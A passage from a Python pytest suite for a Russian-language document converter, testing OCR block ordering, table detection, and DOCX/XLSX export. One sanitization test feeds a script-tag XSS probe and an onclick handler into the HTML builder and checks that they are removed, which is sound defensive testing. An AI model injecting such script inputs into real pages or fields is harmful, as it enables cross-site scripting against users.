    html_writer.render(model, html_file)
    assert html_file.is_file()
    html_writer.html_to_xlsx(html_file, xlsx_file, sheet_title="HTML Тест")
    assert xlsx_file.is_file()

    wb = openpyxl.load_workbook(xlsx_file)
    ws = wb.active
    assert ws["A1"].value == "Заголовок"
    assert ws["A1"].font.name == "Times New Roman"
    assert ws["A1"].font.bold is True
    assert ws["A1"].fill.start_color.rgb.endswith("1F4E78")
    assert ws["B1"].value == pytest.approx(1234.5)
    assert ws["B1"].font.name == "Arial"
    assert ws.column_dimensions["B"].width > ws.column_dimensions["A"].width


def test_cli_via_html_flag():
    import colibri_converter.cli as cli_mod

    parser = cli_mod.build_parser()
    args = parser.parse_args(["--to", "xlsx", "--via-html", "demo.docx"])
    assert args.output_format == "xlsx"
    assert args.via_html is True


def test_cli_xlsx_engine_choices():
    import colibri_converter.cli as cli_mod

    parser = cli_mod.build_parser()
    for eng in ("builtin", "builtin_html", "office_html", "auto"):
        args = parser.parse_args(["--to", "xlsx", "--xlsx-engine", eng, "demo.docx"])
        assert args.xlsx_engine == eng
    assert engine._resolve_xlsx_engine(None, False) == "builtin"
    assert engine._resolve_xlsx_engine(None, True) == "auto"
    assert engine._resolve_xlsx_engine("office_html", False) == "office_html"
    with pytest.raises(ConversionError):
        engine._resolve_xlsx_engine("unknown_engine", False)


# ---------------------------------------------------------------------------
# Портативный локальный OCR Indra (ONNX Runtime на CPU) + сортировка bbox
# ---------------------------------------------------------------------------


def test_indra_sort_blocks_row_single_column():
    from colibri_converter.render.indra_ocr import OcrBlock, sort_blocks_by_bbox

    blocks = [
        OcrBlock("Text", (40, 420, 500, 460), "Итого к оплате: 15 000 руб.", reading_order=0),
        OcrBlock(
            "Table",
            (40, 180, 550, 390),
            "<table><tr><th>Позиция</th><th>Сумма</th></tr><tr><td>Аренда</td><td>15000</td></tr></table>",
            reading_order=1,
        ),
        OcrBlock("SectionHeader", (40, 30, 550, 70), "# Счёт № 42", reading_order=2),
        OcrBlock("Text", (320, 95, 550, 130), "Дата: 28.12.2026", reading_order=3),
        OcrBlock("Text", (40, 98, 280, 132), "Поставщик: ООО Ромашка", reading_order=4),
    ]

    ordered = sort_blocks_by_bbox(blocks, 600, 800, mode="auto")
    assert "Счёт № 42" in ordered[0].content
    assert "Поставщик" in ordered[1].content
    assert "Дата:" in ordered[2].content
    assert "<table" in ordered[3].content
    assert "Итого к оплате" in ordered[4].content

    raw = sort_blocks_by_bbox(blocks, 600, 800, mode="indra")
    assert "Итого к оплате" in raw[0].content


def test_indra_sort_blocks_xycut_multicolumn():
    from colibri_converter.render.indra_ocr import OcrBlock, sort_blocks_by_bbox

    blocks = [
        OcrBlock("Table", (40, 500, 560, 680), "<table><tr><td>Итого</td></tr></table>", reading_order=0),
        OcrBlock("Text", (320, 240, 560, 360), "Правая 2", reading_order=1),
        OcrBlock("Text", (40, 240, 270, 360), "Левая 2", reading_order=2),
        OcrBlock("Text", (320, 110, 560, 220), "Правая 1", reading_order=3),
        OcrBlock("SectionHeader", (40, 30, 560, 80), "# Заголовок", reading_order=4),
        OcrBlock("Text", (40, 110, 270, 220), "Левая 1", reading_order=5),
    ]

    ordered = sort_blocks_by_bbox(blocks, 600, 800, mode="auto")
    assert [b.content for b in ordered] == [
        "# Заголовок",
        "Левая 1",
        "Левая 2",
        "Правая 1",
        "Правая 2",
        "<table><tr><td>Итого</td></tr></table>",
    ]


def test_indra_markdown_tables_sanitize():
    from colibri_converter.render.indra_ocr import OcrBlock, OcrPage, pages_to_html

    page = OcrPage(
        index=0,
        width=600,
        height=800,
        blocks=[
            OcrBlock("SectionHeader", (40, 20, 550, 60), "## Отчёт **2026**"),
            OcrBlock("Text", (40, 90, 550, 170), "- Первый\n- Второй\n<script>alert(1)</script>"),
            OcrBlock(
                "Table",
                (40, 200, 550, 340),
                '<table><tr><th colspan="2" onclick="evil()">Шапка</th></tr><tr><td>А</td><td>100</td></tr></table>',
            ),
        ],
    )
    out = pages_to_html([page], title="Тест <1>", sort_mode="row")
    assert "<script" not in out
    assert "alert(1)" not in out
    assert "onclick" not in out
    assert "<h2>Отчёт <b>2026</b></h2>" in out
    assert "<p>• Первый</p>" in out
    assert "<p>• Второй</p>" in out
    assert 'colspan="2"' in out
    assert "<title>Тест &lt;1&gt;</title>" in out


def test_indra_portable_model_dir_detection(tmp_path, monkeypatch):
    from colibri_converter.render.indra_ocr import find_portable_model_dir

    model_dir = tmp_path / "models" / "indra"
    model_dir.mkdir(parents=True)
    (model_dir / "rec.onnx").write_bytes(b"onnx")

    found = find_portable_model_dir(model_dir)
    assert found == model_dir.resolve()

    monkeypatch.setenv("INDRA_OCR_MODEL_DIR", str(model_dir))
    assert find_portable_model_dir() == model_dir.resolve()


def test_indra_json_load_and_export_docx_xlsx(tmp_path):
    import json

    docx = pytest.importorskip("docx")
    openpyxl = pytest.importorskip("openpyxl")
    from colibri_converter.render.indra_ocr import indra_json_to_docx, indra_json_to_xlsx

    payload = {
        "pages": [
            {
                "width": 600,
                "height": 800,
                "blocks": [
                    {
                        "label": "Table",
                        "bbox": [40, 180, 560, 340],
                        "reading_order": 0,
                        "text": (
                            '<table><tr><th colspan="2">Сводка</th></tr>'
                            "<tr><td>Товар</td><td>1234.5</td></tr></table>"
                        ),
                    },
                    {
                        "label": "SectionHeader",
                        "bbox": [40, 40, 560, 90],
                        "reading_order": 1,
                        "text": "# Отчёт за декабрь",
                    },
                ],
            }
        ]
    }
    src_json = tmp_path / "results.json"
    src_json.write_text(json.dumps(payload, ensure_ascii=False), encoding="utf-8")

    out_docx = tmp_path / "out.docx"
    indra_json_to_docx(src_json, out_docx, sort_mode="auto")
    doc = docx.Document(str(out_docx))
    assert any("Отчёт за декабрь" in p.text for p in doc.paragraphs)
    assert len(doc.tables) == 1
    assert "Сводка" in doc.tables[0].cell(0, 0).text

    out_xlsx = tmp_path / "out.xlsx"
    indra_json_to_xlsx(src_json, out_xlsx, sort_mode="auto")
    wb = openpyxl.load_workbook(str(out_xlsx))
    ws = wb.active
    values = [c.value for row in ws.iter_rows() for c in row if c.value is not None]
    assert "Отчёт за декабрь" in values
    assert "Сводка" in values
    assert 1234.5 in values


def test_indra_missing_dependency_error(tmp_path, monkeypatch):
    from colibri_converter.engine import ConversionError, image_to_xlsx
    from colibri_converter.render import indra_ocr

    PIL_Image = pytest.importorskip("PIL.Image")
    img_path = tmp_path / "scan.png"
    PIL_Image.new("RGB", (200, 100), "white").save(img_path)

    def _fail(*_args, **_kwargs):
        raise indra_ocr.IndraUnavailableError("Пакет indra-ocr не установлен.")

    monkeypatch.setattr(indra_ocr, "_default_indra_runner", _fail)
    with pytest.raises(ConversionError, match="indra-ocr"):
        image_to_xlsx(img_path, tmp_path / "out.xlsx")


def test_cli_accepts_indra_flags():
    from colibri_converter.cli import build_parser

    args = build_parser().parse_args(
        [
            "--to", "xlsx",
            "--ocr-engine", "indra",
            "--ocr-sort", "xycut",
            "--ocr-threads", "4",
            "--ocr-model-dir", "models/indra",
            "scan.pdf",
        ]
    )
    assert args.output_format == "xlsx"
    assert args.ocr_engine == "indra"
    assert args.ocr_sort == "xycut"
    assert args.ocr_threads == 4
    assert args.ocr_model_dir == Path("models/indra")


def test_indra_header_two_addresses_grouped_as_layout_table():
    from colibri_converter.render.indra_ocr import OcrBlock, OcrPage, build_export_bundle

    page = OcrPage(
        index=0,
        width=600.0,
        height=800.0,
        blocks=[
            OcrBlock("Text", (40, 40, 250, 60), "От: ООО «Альфа»", reading_order=0),
            OcrBlock("Text", (340, 40, 560, 60), "Кому: АО «Бета»", reading_order=1),
            OcrBlock("Text", (40, 64, 250, 82), "Москва, ул. Ленина, 1", reading_order=2),
            OcrBlock("Text", (340, 64, 560, 82), "СПб, Невский пр., 10", reading_order=3),
            OcrBlock("Text", (40, 140, 560, 165), "Уважаемые коллеги!", reading_order=4),
        ],
    )
    html_text, images_map = build_export_bundle([page], sort_mode="auto")
    assert images_map == {}
    assert html_text.count('<table data-layout="true"') == 1
    assert "От: ООО «Альфа»" in html_text
    assert "Кому: АО «Бета»" in html_text
    assert "Москва, ул. Ленина, 1" in html_text
    assert "СПб, Невский пр., 10" in html_text
    assert "Уважаемые коллеги!" in html_text
    td_split = html_text.split("<td ")
    assert len(td_split) == 3
    assert "От: ООО «Альфа»" in td_split[1]
    assert "Москва, ул. Ленина, 1" in td_split[1]
    assert "Кому: АО «Бета»" in td_split[2]
    assert "СПб, Невский пр., 10" in td_split[2]


def test_indra_picture_token_and_manual_regions(tmp_path):
    import io

    from colibri_converter.render.indra_ocr import (
        OcrBlock,
        OcrPage,
        apply_manual_regions,
        build_export_bundle,
    )

    PIL_Image = pytest.importorskip("PIL.Image")
    img_path = tmp_path / "doc.png"
    PIL_Image.new("RGB", (600, 400), "white").save(img_path)

    page = OcrPage(index=0, width=600.0, height=400.0, blocks=[])
    kept = OcrBlock("Text", (20, 20, 280, 50), "Неизменённый текст", modified=False)
    to_pic = OcrBlock("Text", (400, 20, 560, 120), "", modified=True)
    to_pic.label = "Picture"
    new_tbl = OcrBlock("Table", (20, 150, 560, 300), "", modified=True)

    called_crops: list[str] = []

    def fake_runner(crop_path, **_kwargs):
        called_crops.append(Path(crop_path).name)
        return [
            OcrPage(
                index=0,
                width=540.0,
                height=150.0,
                blocks=[
                    OcrBlock("Text", (10, 10, 180, 30), "Товар"),
                    OcrBlock("Text", (250, 10, 350, 30), "Цена"),
                    OcrBlock("Text", (10, 50, 180, 70), "Яблоки"),
                    OcrBlock("Text", (250, 50, 350, 70), "150"),
                ],
            )
        ]

    updated = apply_manual_regions(
        img_path,
        page,
        [kept, to_pic, new_tbl],
        runner=fake_runner,
    )
    assert len(called_crops) == 1
    assert len(updated.blocks) == 3
    assert updated.blocks[0].content == "Неизменённый текст"
    assert updated.blocks[1].label == "Picture"
    assert updated.blocks[1].image_bytes is not None
    assert updated.blocks[2].label == "Table"
    assert "<table" in updated.blocks[2].content

    html_text, images_map = build_export_bundle([updated], sort_mode="auto")
    assert len(images_map) == 1
    tok = next(iter(images_map))
    assert tok in html_text
    raw_png, _w, _h = images_map[tok]
    with PIL_Image.open(io.BytesIO(raw_png)) as im:
        assert im.width > 10 and im.height > 10


def test_indra_export_layout_and_picture_to_docx_and_xlsx(tmp_path):
    import io

    from colibri_converter.engine import ocr_pages_to_docx, ocr_pages_to_xlsx
    from colibri_converter.render.indra_ocr import OcrBlock, OcrPage

    PIL_Image = pytest.importorskip("PIL.Image")
    docx = pytest.importorskip("docx")
    openpyxl = pytest.importorskip("openpyxl")

    buf = io.BytesIO()
    PIL_Image.new("RGB", (80, 40), (74, 147, 168)).save(buf, format="PNG")
    logo_bytes = buf.getvalue()

    src = tmp_path / "letter.png"
    src.write_bytes(logo_bytes)

    page = OcrPage(
        index=0,
        width=600.0,
        height=800.0,
        blocks=[
            OcrBlock("Picture", (40, 20, 140, 80), "", image_bytes=logo_bytes),
            OcrBlock("Text", (300, 20, 560, 80), "ООО «Колибри»"),
            OcrBlock("Text", (40, 120, 260, 160), "Адрес слева"),
            OcrBlock("Text", (340, 120, 560, 160), "Адрес справа"),
            OcrBlock(
                "Table",
                (40, 220, 560, 340),
                '<table><tr><th>Наименование</th><th>Сумма</th></tr>'
                '<tr><td>Услуга</td><td>2500</td></tr></table>',
            ),
        ],
    )

    out_docx = tmp_path / "out.docx"
    ocr_pages_to_docx(src, [page], out_docx)
    d = docx.Document(str(out_docx))
    assert len(d.tables) == 3
    assert len(d.inline_shapes) == 1
    assert "ООО «Колибри»" in d.tables[0].cell(0, 1).text
    assert "Адрес слева" in d.tables[1].cell(0, 0).text
    assert "Адрес справа" in d.tables[1].cell(0, 1).text
    assert d.tables[2].cell(1, 0).text == "Услуга"

    out_xlsx = tmp_path / "out.xlsx"
    ocr_pages_to_xlsx(src, [page], out_xlsx)
    wb = openpyxl.load_workbook(str(out_xlsx))
    ws = wb.active
    assert len(ws._images) == 1
    vals = [c.value for row in ws.iter_rows() for c in row if c.value is not None]
    assert "ООО «Колибри»" in vals
    assert "Адрес слева" in vals
    assert "Адрес справа" in vals
    assert 2500 in vals


def test_indra_page_from_obj_uses_fallback_size_not_max_bbox():
    from types import SimpleNamespace

    from colibri_converter.render.indra_ocr import _page_from_obj

    fake_page = SimpleNamespace(
        blocks=[
            {"label": "Text", "bbox": [120, 140, 700, 320], "text": "Левый блок"},
            {"label": "Text", "bbox": [900, 140, 1200, 600], "text": "Правый блок"},
        ],
        markdown="",
    )
    parsed = _page_from_obj(fake_page, 0, fallback_size=(1654.0, 2339.0))
    assert parsed.width == 1654.0
    assert parsed.height == 2339.0


def test_indra_blocks_to_html_table_global_columns_and_native():
    from colibri_converter.render.indra_ocr import OcrBlock, _blocks_to_html_table

    native = _blocks_to_html_table(
        [OcrBlock("Table", (0, 0, 400, 200), "<table><tr><th>A</th><th>B</th></tr></table>")]
    )
    assert "<th>A</th>" in native and "<th>B</th>" in native

    aligned = _blocks_to_html_table(
        [
            OcrBlock("Text", (10, 10, 90, 30), "№"),
            OcrBlock("Text", (140, 10, 300, 30), "Услуга"),
            OcrBlock("Text", (360, 10, 460, 30), "Сумма"),
            OcrBlock("Text", (10, 50, 90, 70), "1"),
            OcrBlock("Text", (360, 50, 460, 70), "147850"),
        ]
    )
    assert "<tr><td>1</td><td></td><td>147850</td></tr>" in aligned


def test_indra_detect_extra_pictures_finds_stamp_and_logo(tmp_path):
    pytest.importorskip("numpy")
    PIL_Image = pytest.importorskip("PIL.Image")
    PIL_ImageDraw = pytest.importorskip("PIL.ImageDraw")

    from colibri_converter.render.indra_ocr import OcrBlock, OcrPage, detect_extra_pictures

    img = PIL_Image.new("RGB", (800, 1000), "white")
    draw = PIL_ImageDraw.Draw(img)
    # Чёрный логотип-кольцо вверху по центру
    draw.ellipse((340, 40, 460, 160), outline="black", width=12)
    # Синяя круглая печать внизу по центру
    draw.ellipse((340, 620, 480, 760), outline=(20, 90, 200), width=10)
    src = tmp_path / "baur_mock.png"
    img.save(src)

    page = OcrPage(
        index=0,
        width=800.0,
        height=1000.0,
        blocks=[
            OcrBlock("Text", (40, 50, 260, 170), "Адрес слева"),
            OcrBlock("Text", (540, 50, 760, 170), "Адрес справа"),
        ],
    )
    found = detect_extra_pictures(src, [page])
    assert found >= 2
    pics = [b for b in page.blocks if b.label == "Picture"]
    assert len(pics) >= 2
    assert all(b.image_bytes for b in pics)


def test_indra_positioned_docx_textboxes_and_xlsx_grid(tmp_path):
    import io
    import zipfile

    from colibri_converter.engine import ocr_pages_to_docx, ocr_pages_to_xlsx
    from colibri_converter.render.indra_ocr import OcrBlock, OcrPage

    PIL_Image = pytest.importorskip("PIL.Image")
    openpyxl = pytest.importorskip("openpyxl")

    buf = io.BytesIO()
    PIL_Image.new("RGB", (100, 100), (20, 90, 200)).save(buf, format="PNG")
    pic_bytes = buf.getvalue()
    src = tmp_path / "positioned.png"
    src.write_bytes(pic_bytes)

    page = OcrPage(
        index=0,
        width=1654.0,
        height=2339.0,
        blocks=[
            OcrBlock("Text", (100, 120, 600, 340), "ТОО «Альфа»\nБИН 123456"),
            OcrBlock("Picture", (720, 100, 920, 300), "", image_bytes=pic_bytes),
            OcrBlock("Text", (1050, 120, 1550, 340), "ТОО «Бета»\nАлматы"),
            OcrBlock("Text", (500, 420, 1150, 490), "ПРЕЙСКУРАНТ ЦЕН"),
            OcrBlock(
                "Table",
                (100, 560, 1550, 980),
                "<table><tr><th>№</th><th>Услуга</th><th>Цена</th></tr>"
                "<tr><td>1</td><td>Охрана</td><td>147850</td></tr></table>",
            ),
        ],
    )

    out_docx = tmp_path / "pos.docx"
    ocr_pages_to_docx(src, [page], out_docx, layout_mode="positioned")
    with zipfile.ZipFile(out_docx) as zf:
        doc_xml = zf.read("word/document.xml").decode("utf-8")
    assert "w:txbxContent" in doc_xml
    assert "w:tblpPr" in doc_xml
    assert "wp:anchor" in doc_xml
    assert "ТОО «Альфа»" in doc_xml
    assert "ПРЕЙСКУРАНТ ЦЕН" in doc_xml

    out_xlsx = tmp_path / "pos.xlsx"
    ocr_pages_to_xlsx(src, [page], out_xlsx, layout_mode="positioned")
    wb = openpyxl.load_workbook(str(out_xlsx))
    ws = wb.active
    assert len(ws._images) == 1
    vals = [str(c.value) for row in ws.iter_rows() for c in row if c.value is not None]
    assert any("Альфа" in v for v in vals)
    assert any("Бета" in v for v in vals)
    assert "147850" in vals


def test_indra_manual_table_keeps_coords_and_expands_crop(tmp_path):
    import zipfile
    from defusedxml import ElementTree as ET

    from colibri_converter.engine import ocr_pages_to_docx
    from colibri_converter.render.indra_ocr import (
        OcrBlock,
        OcrPage,
        apply_manual_regions,
    )

    PIL_Image = pytest.importorskip("PIL.Image")
    img_path = tmp_path / "sheet.png"
    PIL_Image.new("RGB", (1654, 2339), "white").save(img_path)

    page = OcrPage(index=0, width=1654.0, height=2339.0, blocks=[])
    drawn_bbox = (120.0, 1000.0, 1480.0, 1500.0)
    manual_tbl = OcrBlock("Table", drawn_bbox, "", modified=True)

    seen_crop_sizes: list[tuple[int, int]] = []

    def fake_runner(crop_path, **_kwargs):
        with PIL_Image.open(crop_path) as cim:
            seen_crop_sizes.append(cim.size)
        return [
            OcrPage(
                index=0,
                width=float(seen_crop_sizes[-1][0]),
                height=float(seen_crop_sizes[-1][1]),
                blocks=[
                    OcrBlock(
                        "Table",
                        (40, 40, 1400, 540),
                        "<table><tr><th>№</th><th>Сумма</th></tr>"
                        "<tr><td>1</td><td>5000</td></tr></table>",
                    )
                ],
            )
        ]

    updated = apply_manual_regions(img_path, page, [manual_tbl], runner=fake_runner)
    assert len(seen_crop_sizes) == 1
    cw, ch = seen_crop_sizes[0]
    # Должно быть больше нарисованной области за счёт запаса (+2*2) и белых полей (+40*2)
    assert cw == (1480 - 120) + 4 + 80
    assert ch == (1500 - 1000) + 4 + 80
    assert updated.blocks[0].bbox == drawn_bbox

    out_docx = tmp_path / "manual_tbl.docx"
    ocr_pages_to_docx(img_path, [updated], out_docx, layout_mode="positioned")
    with zipfile.ZipFile(out_docx) as zf:
        root = ET.fromstring(zf.read("word/document.xml"))

    ns = {"w": "http://schemas.openxmlformats.org/wordprocessingml/2006/main"}
    tbl_pr = root.find(".//w:tbl/w:tblPr", ns)
    assert tbl_pr is not None
    tags = [el.tag.split("}")[-1] for el in tbl_pr]
    assert tags.index("tblStyle") < tags.index("tblpPr") < tags.index("tblOverlap")
    assert tags.index("tblOverlap") < tags.index("tblW") < tags.index("tblLayout")

    overlap = tbl_pr.find("w:tblOverlap", ns)
    assert overlap is not None and overlap.attrib[f"{{{ns['w']}}}val"] == "overlap"
    tblp = tbl_pr.find("w:tblpPr", ns)
    assert tblp is not None
    tblp_y = int(tblp.attrib[f"{{{ns['w']}}}tblpY"])
    assert tblp_y > 6500


def test_indra_image_runner_uses_pillow_for_bmp_png_jpg_cyrillic(tmp_path, monkeypatch):
    import sys
    import types

    np = pytest.importorskip("numpy")
    pil_image = pytest.importorskip("PIL.Image")
    from colibri_converter.render import indra_ocr

    calls: list[tuple[str, tuple[int, ...]]] = []

    class _FakeBlock:
        def __init__(self, label, bbox, text):
            self.label = label
            self.bbox = bbox
            self.text = text
            self.confidence = 0.99
            self.reading_order = 0

    class _FakePage:
        def __init__(self):
            self.blocks = [_FakeBlock("Text", (10, 10, 150, 40), "Скан тест")]
            self.markdown = "Скан тест"

    class _FakeConverter:
        def convert(self, _path):
            calls.append(("convert", ()))
            raise AssertionError("convert() не должен вызываться для PNG/JPG/BMP")

        def ocr(self, arr):
            assert isinstance(arr, np.ndarray)
            assert arr.ndim == 2 and arr.dtype == np.uint8
            # Прозрачный фон RGBA должен стать белым (255), а не чёрным (0)
            assert int(arr[0, 0]) == 255
            calls.append(("ocr", arr.shape))
            return _FakePage()

    fake_mod = types.ModuleType("indra_ocr")
    fake_mod.load = lambda **_kwargs: _FakeConverter()
    monkeypatch.setitem(sys.modules, "indra_ocr", fake_mod)

    scan_dir = tmp_path / "Сканы"
    scan_dir.mkdir()
    for name, mode, fmt in (
        ("документ_200dpi.png", "RGBA", "PNG"),
        ("фото_100dpi.jpg", "RGB", "JPEG"),
        ("бланк_100dpi.bmp", "RGB", "BMP"),
    ):
        src = scan_dir / name
        if mode == "RGBA":
            img = pil_image.new("RGBA", (220, 120), (255, 255, 255, 0))
        else:
            img = pil_image.new("RGB", (220, 120), (255, 255, 255))
        save_kw = {"dpi": (100, 100)} if "100dpi" in name else {"dpi": (200, 200)}
        img.save(src, format=fmt, **save_kw)
        pages = indra_ocr._default_indra_runner(src)
        assert len(pages) == 1
        assert pages[0].width == 220.0 and pages[0].height == 120.0
        assert pages[0].blocks[0].content == "Скан тест"

    assert len(calls) == 3
    assert all(kind == "ocr" and shape == (120, 220) for kind, shape in calls)


def test_indra_merge_adjacent_text_blocks_keeps_columns_and_obstacles():
    from colibri_converter.render.indra_ocr import OcrBlock, merge_adjacent_text_blocks

    blocks = [
        OcrBlock("Text", (520, 75, 535, 100), "6", reading_order=0),
        OcrBlock("Text", (60, 175, 430, 255), 'ЖШС "АБ "BAUR KZ"', reading_order=1),
        OcrBlock("Text", (60, 260, 445, 315), 'АО "АЛЬФА-БАНК"', reading_order=2),
        OcrBlock("Text", (60, 320, 390, 350), "ЖСК KZ8994703989", reading_order=3),
        OcrBlock("Picture", (520, 170, 740, 350), "", reading_order=4),
        OcrBlock("Text", (840, 175, 1200, 255), 'ТОО "АБ "BAUR KZ"', reading_order=5),
        OcrBlock("Text", (840, 260, 1205, 345), "ИИК KZ8994703989", reading_order=6),
        OcrBlock("Table", (55, 410, 1210, 700), "<table><tr><td>1</td></tr></table>",
                 reading_order=7),
        OcrBlock("Text", (100, 740, 920, 790), "1) первый пункт", reading_order=8),
        OcrBlock("Text", (100, 798, 920, 845), "2) второй пункт", reading_order=9),
    ]
    merged = merge_adjacent_text_blocks(blocks, 1260.0, 1780.0)
    assert [b.label for b in merged] == ["Text", "Text", "Picture", "Text", "Table", "Text"]
    assert merged[0].content.strip() == "6"
    assert "ЖШС" in merged[1].content and "ЖСК" in merged[1].content
    assert "ТОО" in merged[3].content and "ИИК" in merged[3].content
    assert "1) первый пункт" in merged[5].content and "2) второй пункт" in merged[5].content


def test_indra_preview_sort_mode_routes_to_positioned_export(tmp_path, monkeypatch):
    docx = pytest.importorskip("docx")
    openpyxl = pytest.importorskip("openpyxl")
    from colibri_converter.cli import build_parser
    from colibri_converter.engine import _run_indra_to_docx, _run_indra_to_xlsx
    from colibri_converter.render import indra_ocr

    assert "preview" in indra_ocr.OCR_SORT_MODES
    args = build_parser().parse_args(["--ocr-sort", "preview", "scan.pdf"])
    assert args.ocr_sort == "preview"

    src = tmp_path / "scan.pdf"
    src.write_bytes(b"%PDF-1.4\n%%EOF\n")
    sample_pages = [
        indra_ocr.OcrPage(
            index=0,
            width=600.0,
            height=800.0,
            blocks=[
                indra_ocr.OcrBlock("Text", (40, 60, 260, 120), "Левый адрес"),
                indra_ocr.OcrBlock("Text", (340, 60, 560, 120), "Правый адрес"),
            ],
        )
    ]
    seen_modes: list[tuple[str, bool]] = []

    def _fake_run(_src, *, sort_mode="auto", include_pictures=True, **_kw):
        seen_modes.append((sort_mode, include_pictures))
        return sample_pages

    monkeypatch.setattr(indra_ocr, "run_indra_ocr", _fake_run)

    out_docx = tmp_path / "preview.docx"
    res_docx = _run_indra_to_docx(
        src,
        out_docx,
        pages=None,
        ocr_sort="preview",
        ocr_threads=None,
        ocr_model_dir=None,
        started=0.0,
    )
    assert "анализ превью" in res_docx.backend
    doc = docx.Document(str(out_docx))
    xml_text = doc.element.xml
    assert "Левый адрес" in xml_text and "Правый адрес" in xml_text

    out_xlsx = tmp_path / "preview.xlsx"
    res_xlsx = _run_indra_to_xlsx(
        src,
        out_xlsx,
        pages=None,
        ocr_sort="preview",
        ocr_threads=None,
        ocr_model_dir=None,
        xlsx_engine="builtin",
        timeout=60,
        started=0.0,
    )
    assert "анализ превью" in res_xlsx.backend
    wb = openpyxl.load_workbook(str(out_xlsx))
    vals = [c.value for r in wb.active.iter_rows() for c in r if c.value is not None]
    assert "Левый адрес" in vals and "Правый адрес" in vals
    assert seen_modes == [("preview", True), ("preview", True)]


def test_gui_header_displays_colibri_ocr_v1():
    from pathlib import Path

    from colibri_converter import __version__, branding

    assert branding.APP_NAME == "Colibri Converter"
    assert __version__ == "0.4.1"
    gui_src = (
        Path(__file__).resolve().parents[1] / "colibri_converter" / "gui.py"
    ).read_text(encoding="utf-8")
    assert 'QLabel("Colibri OCR")' in gui_src
    assert 'QLabel("v1.0.0")' in gui_src


def test_indra_expand_table_bboxes_snaps_clipped_and_promotes_missed_grid(tmp_path):
    pytest.importorskip("cv2")
    pil_image = pytest.importorskip("PIL.Image")
    pil_draw = pytest.importorskip("PIL.ImageDraw")
    from colibri_converter.render.indra_ocr import (
        OcrBlock,
        OcrPage,
        expand_table_bboxes_to_grid,
    )

    img = pil_image.new("RGB", (1200, 900), (255, 255, 255))
    draw = pil_draw.Draw(img)

    # Малая пропущенная таблица 3 строки x 1 столбец (как ИИН/БИН)
    for y in (80, 120, 160, 200):
        draw.line([(850, y), (1100, y)], fill=(0, 0, 0), width=3)
    draw.line([(850, 80), (850, 200)], fill=(0, 0, 0), width=3)
    draw.line([(1100, 80), (1100, 200)], fill=(0, 0, 0), width=3)

    # Основная таблица с обрезанным правым столбцом и левой границей
    for y in (320, 390, 520, 590):
        draw.line([(60, y), (1140, y)], fill=(0, 0, 0), width=3)
    for x in (60, 220, 620, 920, 1140):
        draw.line([(x, 320), (x, 590)], fill=(0, 0, 0), width=3)

    src = tmp_path / "tables.png"
    img.save(src)

    page = OcrPage(
        index=0,
        width=1200.0,
        height=900.0,
        blocks=[
            OcrBlock("Text", (855, 85, 1060, 195), "ИИН/БИН\n231140024109", reading_order=0),
            OcrBlock(
                "Table",
                (76, 330, 1085, 580),
                "<table><tr><td>Услуга</td></tr></table>",
                reading_order=1,
            ),
            OcrBlock("Text", (80, 660, 620, 720), "Обычный текст под таблицей", reading_order=2),
        ],
    )

    changed = expand_table_bboxes_to_grid(src, [page])
    assert changed >= 2

    promoted = [b for b in page.blocks if b.label == "Table" and "ИИН/БИН" in b.content]
    assert len(promoted) == 1
    assert promoted[0].modified is True
    assert promoted[0].bbox[0] < 850.0 and promoted[0].bbox[2] > 1100.0
    assert promoted[0].bbox[1] < 80.0 and promoted[0].bbox[3] > 200.0

    main_tbl = [b for b in page.blocks if b.label == "Table" and "<table>" in b.content]
    assert len(main_tbl) == 1
    # Уже распознанный нативный <table> Indra не пере-вырезаем при расширении рамки
    assert main_tbl[0].modified is False
    assert main_tbl[0].bbox[0] < 60.0 and main_tbl[0].bbox[2] > 1140.0
    assert main_tbl[0].bbox[1] < 320.0 and main_tbl[0].bbox[3] > 590.0

    bottom_txt = [b for b in page.blocks if b.label == "Text" and "Обычный текст" in b.content]
    assert len(bottom_txt) == 1
    assert bottom_txt[0].modified is False


def test_ocr_to_export_keeps_native_table_html_after_grid_expand(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Расширение границ таблицы сохраняет ровный нативный HTML Indra без повторного OCR."""
    from colibri_converter.render import indra_ocr

    src = tmp_path / "doc.png"
    src.write_bytes(b"fake")
    native_html = (
        "<table><tr><th>Услуга</th><th>Сумма</th></tr>"
        "<tr><td>А</td><td>100</td></tr></table>"
    )
    page = indra_ocr.OcrPage(
        index=0,
        width=1200.0,
        height=900.0,
        blocks=[
            indra_ocr.OcrBlock(
                "Table",
                (76.0, 330.0, 1085.0, 580.0),
                native_html,
                reading_order=0,
            ),
        ],
    )
    calls: list[Path] = []

    def fake_runner(path: Path, **_kwargs: object) -> list[indra_ocr.OcrPage]:
        calls.append(Path(path))
        return [page]

    class _FakeImg:
        size = (1200, 900)

        def convert(self, _mode: str) -> "_FakeImg":
            return self

        def crop(self, _box: tuple[int, int, int, int]) -> "_FakeImg":
            return self

        def save(self, buf: object, format: str = "PNG") -> None:
            buf.write(b"png")  # type: ignore[attr-defined]

    monkeypatch.setattr(indra_ocr, "render_page_image", lambda *_a, **_kw: _FakeImg())
    monkeypatch.setattr(
        indra_ocr, "_detect_table_grid_boxes", lambda _arr: [(60, 320, 1140, 590, 4, 5)]
    )
    monkeypatch.setattr(indra_ocr, "detect_extra_pictures", lambda *_a, **_kw: 0)
    monkeypatch.setattr(indra_ocr, "populate_picture_crops", lambda *_a, **_kw: None)

    import sys
    import types

    fake_np = types.SimpleNamespace(uint8="uint8", asarray=lambda *_a, **_kw: None)
    monkeypatch.setitem(sys.modules, "numpy", fake_np)

    html_out, _imgs, n_pages, _warns = indra_ocr.ocr_to_export(
        src, sort_mode="preview", runner=fake_runner
    )
    assert n_pages == 1
    assert calls == [src]  # не было повторного вызова OCR на обрезанном фрагменте
    assert page.blocks[0].bbox[0] < 60.0 and page.blocks[0].bbox[2] > 1140.0
    assert page.blocks[0].modified is False
    assert "<th>Услуга</th><th>Сумма</th>" in html_out


def test_repair_merged_header_row_splits_only_header_and_keeps_body(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Склеенная шапка многоколоночной таблицы чинится по сетке без правки строк тела."""
    import io

    pil_image = pytest.importorskip("PIL.Image")
    from colibri_converter.render import indra_ocr

    img = pil_image.new("RGB", (600, 220), (255, 255, 255))
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    table_png = buf.getvalue()

    # 6 колонок в сетке (0..100, 100..200, ..., 500..600)
    fake_boxes = [(c * 100 + 2, 4, (c + 1) * 100 - 2, 76) for c in range(6)]
    monkeypatch.setattr(indra_ocr, "_detect_table_header_cell_boxes", lambda _png: fake_boxes)

    broken_html = (
        "<table>"
